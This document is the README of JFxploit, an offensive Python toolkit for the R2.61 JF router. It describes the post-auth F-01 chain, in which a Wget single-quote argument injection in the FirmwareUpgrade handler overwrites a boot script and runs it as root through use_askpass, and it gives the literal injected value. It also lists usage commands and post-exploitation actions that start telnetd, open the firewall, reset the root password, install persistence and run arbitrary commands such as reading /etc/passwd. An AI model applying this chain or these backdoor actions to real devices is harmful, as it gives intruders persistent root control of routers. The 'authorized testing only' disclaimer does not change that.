# JFxploit

A Python CLI toolkit for exploiting the R2.61 JF router web interface. It currently ships the **F-01** post-auth `FirmwareUpgrade`/askpass exploit, with callback-based execution verification, post-exploitation actions, and telnet access verification.

> **Intended for authorized security research and penetration testing only.**

---

## Features

- F-01 post-auth exploit, selectable explicitly or through `--exploit auto`
- Composable post-exploitation actions: start telnetd, open firewall, set root password, install persistence
- Custom command injection via `--action custom --cmd`
- Callback-based payload staging and execution-beacon verification for F-01
- Per-exploit `enabled` flag: disabled exploits are hidden from listing and blocked from execution
- Telnet reachability verification after exploitation
- Rich terminal output with configuration summary

---

## Requirements

- Python 3.11+
- [uv](https://docs.astral.sh/uv/) (recommended) or pip

---

## Installation

```bash
git clone <repo-url>
cd JFxploit

# with uv (recommended)
uv sync

# or with pip
pip install -e .
```

---

## Quick Start

```bash
# F-01 with all default actions (auto selects the only registered exploit)
uv run jfxploit run 192.168.29.1 --user admin --password '<adminpass>' \
  --callback-host 192.168.29.50

# Explicit exploit selection
uv run jfxploit run 192.168.29.1 --exploit f01 --user admin --password '<adminpass>' \
  --callback-host 192.168.29.50 --action telnet --action iptables

# Run only selected actions
uv run jfxploit run 192.168.29.1 --action telnet --action iptables

# Inject a custom shell command
uv run jfxploit run 192.168.29.1 --action custom --cmd 'cat /etc/passwd'

# Multiple custom commands
uv run jfxploit run 192.168.29.1 --action custom --cmd 'id' --cmd 'uname -a'

# Mix actions: open telnet, then run a custom command
uv run jfxploit run 192.168.29.1 --action telnet --action iptables --action custom --cmd 'ls /flash2'
```

---

## Commands

### `jfxploit run`

```text
Usage: jfxploit run [OPTIONS] TARGET

Arguments:
  TARGET    Router IP or hostname  [required]

Options:
  -p, --port          INTEGER  Web UI port [default: 80]
  -u, --user          TEXT     Admin username [default: superadmin]
  -P, --password      TEXT     Admin password
  -r, --root-pass     TEXT     Root password to set on the router
  -t, --telnet-port   INTEGER  Telnet port to open [default: 23]
  -e, --exploit       TEXT     Exploit ID or 'auto' [default: auto]
      --callback-host TEXT     Host/IP reachable from the router for F-01 staging
                                 [default: auto-detected route address]
      --callback-port INTEGER  Local callback HTTP port for F-01 [default: 0 = random]
      --helper-path   TEXT     Existing executable overwritten as the F-01 helper
                                 [default: /tmp/etc/init.d/rcS]
  -a, --action        TEXT     Action(s) to perform (repeatable) [default: all]
  -c, --cmd           TEXT     Shell command to inject (repeatable, requires --action custom)
      --no-verify              Skip telnet verification after exploitation
      --list-exploits          Show available exploits and exit
      --list-actions           Show available actions and exit
```

`jfxploit run` prints the failure cause and exits with status 1 when exploitation fails. If `--callback-host` is omitted, JFxploit uses the local address of the route to the target.

### `jfxploit exploits`

List all enabled exploit modules with their auth requirement and description.

### `jfxploit actions`

List all available post-exploitation actions.

---

## Exploits

| ID | Auth | Vector |
| ----- | ------------ | -------- |
| f01 | Post-Auth | `FirmwareUpgrade` Wget single-quote argument injection to `use_askpass` |

`--exploit auto` is the default and selects `f01`, the only registered exploit. Because F-01 overwrites an existing executable file on the router, use it only on an authorized target and choose `--helper-path` accordingly.

### F-01: FirmwareUpgrade Wget askpass RCE

`f01` targets the R2.61 EasyMesh `FirmwareUpgrade` handler. It is a post-auth, admin-group chain:

1. It logs into the Mesh API (`RequestMethod: Login`) and uses the returned `uid` as the `Cookie`.
2. The first `FirmwareUpgrade` request uses the Wget single-quote breakout to add `--output-document=<helper_path>`, overwriting an existing executable `/tmp` file with the payload script. Wget preserves the existing file's execute mode (the stock boot-created `/tmp/etc/init.d/rcS` is mode 0755).
3. The second request sends `a' -e use_askpass=<helper_path> 'http://127.0.0.1:1/x`. Wget runs the overwritten helper as root; the script runs the requested actions and then requests a random-path callback URL. The tool only reports success when that beacon arrives.

The handler response is `{"status":"ERROR","message":"Failed to download firmware or signature file"}` even when the chain succeeds; the beacon is the success signal. Both requests require an admin-group mesh session. The callback host must be reachable from the router, and `helper_path` must already exist and be executable before the first request. The default helper is the volatile boot copy `/tmp/etc/init.d/rcS`; do not point this at a persistent file you need.

### How the CLI runs F-01

1. `jfxploit run` parses the target, credentials, action flags and F-01 options. `actions.build_payload` turns the selected actions into shell commands.
2. The exploit registry resolves `f01`; `f01.run` validates the helper path, logs into the Mesh API for a `uid`, and starts the callback server.
3. F-01 sends the two `FirmwareUpgrade` requests and waits for the helper's callback beacon. It reports success only after the beacon arrives.
4. If a telnet action was selected and verification is not disabled, the CLI then probes the target's telnet port.

### Disabling an exploit

Set `enabled = False` in the module file (`jfxploit/exploits/f01_wget_askpass.py`). Disabled exploits are hidden from `jfxploit exploits` and cannot be selected explicitly or via auto-select.

---

## Actions

| Action | Effect |
| ------------ | -------- |
| `telnet` | Start `telnetd` daemon on the router |
| `iptables` | Insert firewall rule to allow inbound traffic on the telnet port |
| `rootpass` | Set a custom root password via `passwd` |
| `persist` | Write a startup script to `/flash2/pfrm2.0/etc/customInit` so telnet and the root password survive reboots |
| `custom` | Inject arbitrary shell command(s) supplied via `--cmd` |
| `all` | Run `telnet`, `iptables`, `rootpass`, and `persist` (not `custom`) |

---

## Project Structure

```text
jfxploit/
├── core/
│   ├── models.py       - Target, ExploitResult, ActionType dataclasses
│   ├── session.py      - Web UI and Mesh API login helpers
│   └── callback.py     - F-01 payload/beacon HTTP callback server
├── exploits/
│   ├── base.py         - Exploit Protocol definition
│   ├── registry.py     - Exploit lookup, auto-selection, enabled filtering
│   └── f01_wget_askpass.py - R2.61 FirmwareUpgrade/askpass exploit
├── actions/
│   ├── commands.py     - Shell command builders for each action
│   └── verify.py       - TCP telnet reachability check
└── cli.py              - Typer CLI entrypoint
```

The `tests/` directory contains the pytest suite for the Mesh login, callback server, F-01 request flow, and CLI error handling.

---

## Adding a New Exploit

Create `jfxploit/exploits/fXX_name.py` with the following module-level variables and a `run` function:

```python
import httpx
from ..core.models import ExploitResult, Target

id = "fXX"
name = "Short human-readable name"
description = "One-line description shown in jfxploit exploits"
requires_auth = True   # or False for pre-auth
enabled = True

def run(target: Target, commands: list[str]) -> ExploitResult:
    # Deliver commands through this exploit's vector. Return success only
    # after an independent execution signal (for example a callback beacon).
    ...
    return ExploitResult(success=True, exploit_id=id, message="Payload delivered")
```

Then register it in `jfxploit/exploits/registry.py`:

```python
from . import fXX_name

_EXPLOITS: dict[str, ModuleType] = {
    ...
    "fXX": fXX_name,
}
_AUTO_ORDER = [..., "fXX"]
```

Omit an exploit from `_AUTO_ORDER` when it needs explicit operator intent.

---

## Tests

```bash
uv run --with pytest pytest -q
```

---

## License

See [LICENSE](./LICENSE.md) for details.
